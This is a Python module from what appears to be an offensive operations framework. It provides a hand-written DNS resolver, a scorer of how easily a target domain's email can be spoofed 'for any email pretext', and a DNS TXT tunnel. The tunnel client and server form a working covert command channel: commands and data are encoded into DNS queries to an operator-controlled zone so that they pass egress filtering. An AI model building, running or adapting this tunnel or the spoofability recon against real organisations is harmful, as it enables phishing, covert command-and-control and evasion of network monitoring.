"""Dependency-free DNS: resolver, mail-security posture checks, and a TXT tunnel.

The framework needs DNS for three things, none of which justify pulling dnspython
into an operator host that may be air-gapped:

1. Recon — MX discovery, SPF/DMARC/DKIM posture, certificate-transparency pivots.
2. Delivery — which host actually accepts mail for a target domain, and whether
   the domain is a catch-all.
3. Channel — a fallback command channel that survives egress filtering on 53.
"""
from __future__ import annotations

import base64
import binascii
import json
import os
import random
import socket
import struct
import time
import zlib
from dataclasses import dataclass, field
from typing import Any

QTYPE = {"A": 1, "NS": 2, "CNAME": 5, "SOA": 6, "PTR": 12, "MX": 15, "TXT": 16,
         "AAAA": 28, "SRV": 33, "CAA": 257}
QTYPE_REV = {v: k for k, v in QTYPE.items()}

DEFAULT_SERVERS = ["1.1.1.1", "8.8.8.8", "9.9.9.9"]


# --------------------------------------------------------------------------- wire format
def encode_name(name: str) -> bytes:
    out = b""
    for label in name.rstrip(".").split("."):
        if not label:
            continue
        try:
            raw = label.encode("idna")
        except UnicodeError:
            raw = label.encode()
        if len(raw) > 63:
            raise ValueError(f"DNS label too long: {label!r}")
        out += bytes([len(raw)]) + raw
    return out + b"\x00"


def read_name(msg: bytes, off: int) -> tuple[str, int]:
    labels: list[str] = []
    jumped = False
    end = off
    for _ in range(128):  # pointer-loop guard
        if off >= len(msg):
            raise ValueError("truncated name")
        ln = msg[off]
        if ln & 0xC0 == 0xC0:
            if off + 1 >= len(msg):
                raise ValueError("truncated compression pointer")
            ptr = ((ln & 0x3F) << 8) | msg[off + 1]
            if ptr >= len(msg):
                raise ValueError("compression pointer out of bounds")
            if not jumped:
                end = off + 2
                jumped = True
            off = ptr
            continue
        if ln & 0xC0:
            raise ValueError(f"reserved label type 0x{ln:02x}")
        if ln == 0:
            if not jumped:
                end = off + 1
            break
        off += 1
        if off + ln > len(msg):
            raise ValueError("truncated label")
        raw_label = msg[off:off + ln]
        try:
            labels.append(raw_label.decode("idna"))
        except (UnicodeError, ValueError):
            labels.append(raw_label.decode("utf-8", errors="replace"))
        off += ln
    else:
        raise ValueError("compression pointer loop")
    return ".".join(labels), end


def build_query(qid: int, qname: str, qtype: str | int) -> bytes:
    if isinstance(qtype, str):
        qtype = QTYPE[qtype.upper()]
    header = struct.pack(">HHHHHH", qid, 0x0100, 1, 0, 0, 0)
    return header + encode_name(qname) + struct.pack(">HH", qtype, 1)


@dataclass
class Record:
    name: str
    rtype: str
    ttl: int
    data: Any

    def __str__(self) -> str:
        return f"{self.name} {self.ttl} {self.rtype} {self.data}"


def parse_response(msg: bytes) -> dict[str, Any]:
    qid, flags, qd, an, ns, ar = struct.unpack(">HHHHHH", msg[:12])
    res: dict[str, Any] = {
        "id": qid,
        "qr": bool(flags & 0x8000),
        "rcode": flags & 0xF,
        "aa": bool(flags & 0x0400),
        "tc": bool(flags & 0x0200),
        "answers": [], "authority": [], "additional": [],
    }
    off = 12
    for _ in range(qd):
        _, off = read_name(msg, off)
        off += 4
        if off > len(msg):
            return res
    for section, count in (("answers", an), ("authority", ns), ("additional", ar)):
        for _ in range(count):
            try:
                name, off = read_name(msg, off)
            except ValueError:
                return res  # truncated/corrupt RR: keep what parsed cleanly
            if off + 10 > len(msg):
                return res
            rtype, rclass, ttl, rdlen = struct.unpack(">HHIH", msg[off:off + 10])
            off += 10
            if off + rdlen > len(msg):
                return res
            rdata = msg[off:off + rdlen]
            rdata_start = off
            off += rdlen
            tname = QTYPE_REV.get(rtype, str(rtype))
            try:
                if rtype == 1:
                    value: Any = socket.inet_ntoa(rdata)
                elif rtype == 28:
                    value = socket.inet_ntop(socket.AF_INET6, rdata)
                elif rtype in (2, 5, 12):
                    value, _ = read_name(msg, off - rdlen)
                elif rtype == 15:
                    pref = struct.unpack(">H", rdata[:2])[0]
                    host, _ = read_name(msg, off - rdlen + 2)
                    value = {"preference": pref, "exchange": host}
                elif rtype == 16:
                    parts, i = [], 0
                    while i < len(rdata):
                        ln = rdata[i]
                        if i + 1 + ln > len(rdata):
                            break  # truncated character-string: keep complete prefix
                        parts.append(rdata[i + 1:i + 1 + ln].decode("utf-8", errors="replace"))
                        i += 1 + ln
                    value = "".join(parts)
                elif rtype == 6:
                    mname, p = read_name(msg, off - rdlen)
                    rname, p = read_name(msg, p)
                    serial, refresh, retry, expire, minimum = struct.unpack(">IIIII", msg[p:p + 20])
                    value = {"mname": mname, "rname": rname, "serial": serial}
                elif rtype == 33:
                    prio, weight, port = struct.unpack(">HHH", rdata[:6])
                    target, _ = read_name(msg, off - rdlen + 6)
                    value = {"priority": prio, "weight": weight, "port": port, "target": target}
                elif rtype == 257:
                    value = rdata.decode("ascii", errors="replace")
                else:
                    value = rdata.hex()
            except Exception:  # malformed RR: keep the raw bytes rather than dying
                value = rdata.hex()
            res[section].append(Record(name, tname, ttl, value))
    return res


# --------------------------------------------------------------------------- transport
def query(qname: str, qtype: str, server: str | None = None, timeout: float = 2.0,
          retries: int = 2, tcp: bool = False, port: int = 53) -> dict[str, Any]:
    import secrets as _secrets

    servers = [server] if server else DEFAULT_SERVERS[:]
    last: Exception | None = None
    for attempt in range(retries + 1):
        srv = servers[attempt % len(servers)]
        try:
            qid = _secrets.randbits(16)
            packet = build_query(qid, qname, qtype)
            if tcp:
                raw = _tcp_exchange(srv, packet, timeout, port)
            else:
                raw = _udp_exchange(srv, packet, timeout, port)
            res = parse_response(raw)
            if res["id"] != qid:
                raise ValueError("transaction id mismatch")
            if not res.get("qr"):
                raise ValueError("QR bit not set")
            if res["rcode"] in (2, 5):  # SERVFAIL / REFUSED: try the next server
                raise RuntimeError(f"server returned rcode {res['rcode']}")
            if res["tc"] and not tcp:
                return query(qname, qtype, srv, timeout, 0, tcp=True, port=port)
            return res
        except Exception as exc:
            last = exc
            if attempt < retries:
                time.sleep(0.15 * (attempt + 1))
    raise RuntimeError(f"DNS query {qname}/{qtype} failed: {last}")


def _udp_exchange(server: str, packet: bytes, timeout: float, port: int = 53) -> bytes:
    fam = socket.AF_INET6 if ":" in server else socket.AF_INET
    with socket.socket(fam, socket.SOCK_DGRAM) as s:
        s.settimeout(timeout)
        s.connect((server, port))  # connected UDP: kernel filters spoofed sources
        s.send(packet)
        return s.recv(65535)


def _tcp_exchange(server: str, packet: bytes, timeout: float, port: int = 53) -> bytes:
    fam = socket.AF_INET6 if ":" in server else socket.AF_INET
    deadline = time.monotonic() + timeout
    with socket.socket(fam, socket.SOCK_STREAM) as s:
        s.settimeout(timeout)
        s.connect((server, port))
        s.sendall(struct.pack(">H", len(packet)) + packet)
        hdr = _recv_exact(s, 2, deadline)
        (ln,) = struct.unpack(">H", hdr)
        return _recv_exact(s, ln, deadline)


def _recv_exact(s: socket.socket, n: int, deadline: float | None = None) -> bytes:
    buf = b""
    while len(buf) < n:
        if deadline is not None:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                raise TimeoutError("DNS TCP read exceeded overall deadline")
            s.settimeout(remaining)
        chunk = s.recv(n - len(buf))
        if not chunk:
            raise ConnectionError("connection closed")
        buf += chunk
    return buf


# --------------------------------------------------------------------------- helpers
def _values(res: dict[str, Any], rtype: str) -> list[Any]:
    return [r.data for r in res.get("answers", []) if r.rtype == rtype]


def mx(domain: str, server: str | None = None) -> list[dict[str, Any]]:
    try:
        values = [v for v in _values(query(domain, "MX", server), "MX")
                  if isinstance(v, dict) and "preference" in v and "exchange" in v]
        return sorted(values, key=lambda r: r["preference"])
    except RuntimeError:
        return []


def ns(domain: str, server: str | None = None) -> list[str]:
    try:
        return _values(query(domain, "NS", server), "NS")
    except RuntimeError:
        return []


def a(domain: str, server: str | None = None) -> list[str]:
    try:
        return _values(query(domain, "A", server), "A")
    except RuntimeError:
        return []


def txt(domain: str, server: str | None = None) -> list[str]:
    try:
        return _values(query(domain, "TXT", server), "TXT")
    except RuntimeError:
        return []


def ptr(ip: str, server: str | None = None) -> list[str]:
    import ipaddress

    try:
        addr = ipaddress.ip_address(ip)
    except ValueError:
        return []
    if addr.version == 6:
        rev = ".".join(reversed(addr.exploded.replace(":", ""))) + ".ip6.arpa"
    else:
        rev = ".".join(reversed(ip.split("."))) + ".in-addr.arpa"
    try:
        return _values(query(rev, "PTR", server), "PTR")
    except RuntimeError:
        return []


def spf(domain: str, server: str | None = None) -> dict[str, Any]:
    records = [t for t in txt(domain, server) if t.lower().startswith("v=spf1")]
    rec = records[0] if records else ""
    mechanisms = rec.split()[1:] if rec else []

    def bare(m: str) -> str:
        return m[1:] if m[:1] in ("+", "-", "~", "?") else m

    redirect = None
    for m in mechanisms:
        if m.lower().startswith("redirect="):
            redirect = m.split("=", 1)[1]
    if len(records) > 1:
        policy = "permerror"  # RFC 7208 §3.2: multiple SPF records = PermError
    else:
        policy = "none"
        for m in mechanisms:
            low = m.lower()
            qual = low[:1] if low[:1] in ("+", "-", "~", "?") else "+"
            body = low[1:] if low[:1] in ("+", "-", "~", "?") else low
            if body == "all":
                policy = {"-": "fail", "~": "softfail", "?": "neutral", "+": "permissive"}[qual]
    return {"record": rec, "records": records, "policy": policy, "redirect": redirect,
            "includes": [bare(m)[8:] for m in mechanisms if bare(m).lower().startswith("include:")],
            "ips": [bare(m)[4:] for m in mechanisms if bare(m).lower().startswith("ip4:")
                    or bare(m).lower().startswith("ip6:")]}


def dmarc(domain: str, server: str | None = None) -> dict[str, Any]:
    records = [t for t in txt(f"_dmarc.{domain}", server) if t.lower().startswith("v=DMARC1")]
    rec = records[0] if records else ""
    tags: dict[str, str] = {}
    for part in rec.split(";"):
        if "=" in part:
            k, v = part.split("=", 1)
            tags[k.strip().lower()] = v.strip()
    return {"record": rec, "policy": tags.get("p", "none").lower(),
            "subpolicy": (tags.get("sp") or "").lower() or None, "pct": tags.get("pct", "100"),
            "rua": tags.get("rua", ""), "tags": tags}


def dkim(domain: str, selector: str = "default", server: str | None = None) -> dict[str, Any]:
    name = f"{selector}._domainkey.{domain}"
    records = [t for t in txt(name, server) if "p=" in t]
    rec = records[0] if records else ""
    key = ""
    for part in rec.split(";"):
        if part.strip().startswith("p="):
            key = part.split("=", 1)[1].strip()
    bits = 0
    if key:
        try:
            from cryptography.hazmat.primitives.serialization import load_der_public_key

            pub = load_der_public_key(base64.b64decode(key))
            bits = int(getattr(pub, "key_size", 0) or 0)
        except Exception:
            bits = 0
    return {"selector": selector, "name": name, "record": rec, "has_key": bool(key), "key_bits": bits}


COMMON_SELECTORS = ["default", "google", "selector1", "selector2", "s1", "s2", "k1", "mail",
                    "dkim", "smtp", "mta", "mandrill", "everlytics", "cm", "protonmail"]


def discover_dkim(domain: str, server: str | None = None) -> list[dict[str, Any]]:
    found = []
    for sel in COMMON_SELECTORS:
        try:
            rec = dkim(domain, sel, server)
        except Exception:
            continue
        if rec["has_key"]:
            found.append(rec)
    return found


def mail_posture(domain: str, server: str | None = None) -> dict[str, Any]:
    """Score a domain's inbound spoofability — the first decision in any email pretext."""
    spf_r = spf(domain, server)
    dmarc_r = dmarc(domain, server)
    mx_r = mx(domain, server)
    dkim_r = discover_dkim(domain, server)
    score = 0
    score += {"fail": 0, "softfail": 1, "neutral": 2, "none": 4, "permissive": 5}.get(spf_r["policy"], 4)
    dmarc_policy = str(dmarc_r.get("policy") or "none").lower()
    if str(dmarc_r.get("pct", "100")) == "0":
        dmarc_policy = "none"  # p=reject at pct=0 enforces nothing
    score += {"reject": 0, "quarantine": 2, "none": 4}.get(dmarc_policy, 4)
    if dmarc_r["pct"] not in ("", "100"):
        score += 1
    if dmarc_r["subpolicy"] in (None, "none"):
        score += 1
    return {
        "domain": domain,
        "mx": mx_r,
        "mx_provider": _guess_provider(mx_r),
        "spf": spf_r,
        "dmarc": dmarc_r,
        "dkim": dkim_r,
        "spoof_score": min(score, 10),
        "spoofable": score >= 7,
        "notes": _posture_notes(spf_r, dmarc_r, mx_r),
    }


def _guess_provider(mx_records: list[dict[str, Any]]) -> str:
    hosts = " ".join(str(m.get("exchange", "")).lower() for m in mx_records if isinstance(m, dict))
    table = {
        "protection.outlook": "microsoft365", "mail.protection": "microsoft365",
        "google": "google_workspace", "gmail": "google_workspace",
        "pphosted": "proofpoint", "mimecast": "mimecast", "barracuda": "barracuda",
        "iphmx": "cisco_ironport", "messagelabs": "symantec", "trendmicro": "trend",
    }
    for needle, name in table.items():
        if needle in hosts:
            return name
    return "self_hosted" if hosts else "no_mx"


def _posture_notes(spf_r: dict, dmarc_r: dict, mx_r: list) -> list[str]:
    notes = []
    if not mx_r:
        notes.append("domain publishes no MX records — mail is not accepted directly")
    if spf_r["policy"] in ("none", "permissive"):
        notes.append("SPF absent or permissive")
    if dmarc_r["policy"] == "none":
        notes.append("DMARC absent or p=none (monitor only)")
    if dmarc_r["pct"] not in ("", "100"):
        notes.append(f"DMARC only enforced on pct={dmarc_r['pct']}% of mail")
    if dmarc_r["subpolicy"] in (None, "none"):
        notes.append("no DMARC subdomain policy — subdomain spoofing likely")
    return notes


# --------------------------------------------------------------------------- TXT tunnel
def b32(data: bytes) -> str:
    return base64.b32encode(data).decode().lower().rstrip("=")


def unb32(s: str) -> bytes:
    s = s.upper()
    return base64.b32decode(s + "=" * (-len(s) % 8))


@dataclass
class DnsTunnelClient:
    """Encodes payloads into TXT queries and decodes TXT answers.

    Legacy qname layout:  <seq>.<session>.<chunk0>...<zone>  (single query,
    ~110 compressed bytes — retained for labelling tests/compat).

    v2 (current): fragments the compressed payload across multiple queries,
        v2.<seq>.<idx>.<total>.<session>.<chunk labels...>.<zone>
    Each fragment is ~100 raw bytes so the full qname stays under 253 chars
    for any reasonable zone. The authoritative server ACKs each fragment and
    runs the handler once the set is complete; the final query's TXT answer
    carries the handler reply. Retransmitted fragments are idempotent
    (the server caches both fragments and completed replies).
    """
    zone: str
    server: str | None = None
    session: str = ""
    timeout: float = 2.5
    port: int = 53

    def __post_init__(self) -> None:
        if not self.session:
            self.session = binascii.hexlify(os.urandom(4)).decode()

    # 39 raw bytes -> 63 base32 chars, the maximum DNS label length.
    CHUNK_BYTES = 39
    FRAG_BYTES = 100

    def _qname(self, seq: int, payload: bytes) -> str:
        payload = payload or b"\x00"
        chunks = [b32(payload[i:i + self.CHUNK_BYTES])
                  for i in range(0, len(payload), self.CHUNK_BYTES)]
        qname = ".".join([str(seq), self.session, *chunks, self.zone.rstrip(".")])
        if len(qname) > 253:
            raise ValueError(
                f"tunnel payload too large for one DNS query ({len(qname)} > 253 chars); "
                "split it across multiple seq values"
            )
        return qname

    def _frag_qname(self, seq: int, idx: int, total: int, frag: bytes) -> str:
        encoded = b32(frag)
        labels = [encoded[i:i + 63] for i in range(0, len(encoded), 63)] or [b32(b"")]
        qname = ".".join(["v2", str(seq), str(idx), str(total), self.session,
                          *labels, self.zone.rstrip(".")])
        if len(qname) > 253:
            raise ValueError(f"dns tunnel fragment qname too long ({len(qname)} > 253)")
        return qname

    @staticmethod
    def _decode_reply(answers: list[str]) -> dict[str, Any] | None:
        if not answers:
            return None
        try:
            raw = unb32("".join(answers))
            return json.loads(zlib.decompress(raw))
        except Exception:
            return None

    def send(self, obj: dict[str, Any], seq: int = 0) -> dict[str, Any] | None:
        payload = zlib.compress(json.dumps(obj, separators=(",", ":")).encode())
        frags = [payload[i:i + self.FRAG_BYTES]
                 for i in range(0, len(payload), self.FRAG_BYTES)] or [b"\x00"]
        total = len(frags)
        reply: dict[str, Any] | None = None
        for idx, frag in enumerate(frags):
            qname = self._frag_qname(seq, idx, total, frag)
            res = query(qname, "TXT", self.server, timeout=self.timeout, port=self.port)
            answers = [r.data for r in res.get("answers", []) if r.rtype == "TXT"]
            reply = self._decode_reply([str(a) for a in answers])
            if idx < total - 1:
                if reply and "d" in reply:
                    return reply  # cached final reply replayed on retransmission
                if not reply or not reply.get("_ack"):
                    raise RuntimeError(
                        f"dns tunnel fragment {idx}/{total} not acknowledged (reply={reply!r})")
            elif reply is not None and reply.get("_ack"):
                # Server had the full set from an earlier attempt but this
                # fragment completed a duplicate: ask again with the final
                # fragment; the server replays its cached reply.
                res2 = query(qname, "TXT", self.server, timeout=self.timeout, port=self.port)
                answers2 = [str(r.data) for r in res2.get("answers", []) if r.rtype == "TXT"]
                reply = self._decode_reply(answers2) or reply
        return reply


class DnsTunnelServer:
    """Authoritative-side collector. Bind on :53 for the delegated zone.

    register_zone("zone.tld") at the registrar -> this listener, then run
    `serve()` behind a real handler: `handler(payload, peer)` returns a dict
    that is sent back as TXT.
    """

    def __init__(self, bind: str = "0.0.0.0", port: int = 53, handler=None, zone: str = "") -> None:
        self.bind = bind
        self.port = port
        self.handler = handler
        self.zone = zone.rstrip(".")
        self._zone_len = len(self.zone.split(".")) if self.zone else 0
        self.sock: socket.socket | None = None
        self._stop = False
        self.seen: dict[tuple[str, int], dict[str, Any]] = {}
        # (session, seq) -> {"total": int, "parts": {idx: bytes}}
        self._frags: dict[tuple[str, int], dict[str, Any]] = {}

    def serve_forever(self) -> None:
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind((self.bind, self.port))
        self.port = self.sock.getsockname()[1]
        while not self._stop:
            try:
                data, peer = self.sock.recvfrom(4096)
            except OSError:
                break
            try:
                self._handle(data, peer)
            except Exception:
                continue

    def stop(self) -> None:
        self._stop = True
        if self.sock is not None:
            with __import__("contextlib").suppress(OSError):
                self.sock.close()
            self.sock = None

    def _handle(self, data: bytes, peer) -> None:
        if len(data) < 12:
            return
        qid, flags, qd = struct.unpack(">HHH", data[:6])
        if qd != 1:
            return
        qname, off = read_name(data, 12)
        qtype, qclass = struct.unpack(">HH", data[off:off + 4])
        if qtype != 16:
            return
        labels = qname.split(".")
        if labels and labels[0] == "v2":
            if len(labels) < 7:
                return
            self._handle_frag(qid, qname, qtype, peer, labels)
            return
        if len(labels) < 4:
            return
        try:
            seq = int(labels[0])
        except ValueError:
            return
        session = labels[1]
        # Idempotent replay: resolver/client retransmissions of the same
        # (session, seq) get the cached reply without re-running the handler.
        cached = self.seen.get((session, seq))
        if cached is not None:
            self._respond(qid, qname, qtype, peer, cached)
            return
        zone_labels = self._zone_len or 2
        chunk_labels = labels[2:len(labels) - zone_labels]
        payload = unb32("".join(chunk_labels))
        try:
            obj = json.loads(zlib.decompress(payload))
        except Exception:
            return
        reply = self.handler(obj, peer) if self.handler else {"ok": True}
        self.seen[(session, seq)] = reply
        self._respond(qid, qname, qtype, peer, reply)

    def _handle_frag(self, qid: int, qname: str, qtype: int, peer, labels: list[str]) -> None:
        try:
            seq, idx, total = int(labels[1]), int(labels[2]), int(labels[3])
        except ValueError:
            return
        session = labels[4]
        if total < 1 or total > 512 or idx < 0 or idx >= total:
            return
        cached = self.seen.get((session, seq))
        if cached is not None:
            self._respond(qid, qname, qtype, peer, cached)
            return
        zone_labels = self._zone_len or 2
        chunk_labels = labels[5:len(labels) - zone_labels]
        try:
            frag = unb32("".join(chunk_labels))
        except Exception:
            return
        key = (session, seq)
        state = self._frags.setdefault(key, {"total": total, "parts": {}})
        if state["total"] != total:
            self._frags[key] = state = {"total": total, "parts": {}}
        state["parts"][idx] = frag
        if len(state["parts"]) < total:
            self._respond(qid, qname, qtype, peer, {"_ack": True, "got": idx})
            return
        payload = b"".join(state["parts"][i] for i in range(total))
        del self._frags[key]
        try:
            obj = json.loads(zlib.decompress(payload))
        except Exception:
            return
        reply = self.handler(obj, peer) if self.handler else {"ok": True}
        self.seen[key] = reply
        self._respond(qid, qname, qtype, peer, reply)

    def zone_label_count(self) -> int:
        return getattr(self, "_zone_len", 0)

    def _respond(self, qid: int, qname: str, qtype: int, peer, reply: dict[str, Any]) -> None:
        blob = zlib.compress(json.dumps(reply, separators=(",", ":")).encode())
        encoded = b32(blob)
        chunks = [encoded[i:i + 255] for i in range(0, len(encoded), 255)]
        rdata = b"".join(bytes([len(c)]) + c.encode() for c in chunks)
        # Answer section only; AA=1, RD copied, RA=0, rcode=0
        header = struct.pack(">HHHHHH", qid, 0x8400, 1, 1, 0, 0)
        question = encode_name(qname) + struct.pack(">HH", qtype, 1)
        answer = (b"\xc0\x0c" + struct.pack(">HHIH", 16, 1, 60, len(rdata)) + rdata)
        self.sock.sendto(header + question + answer, peer)  # type: ignore[union-attr]
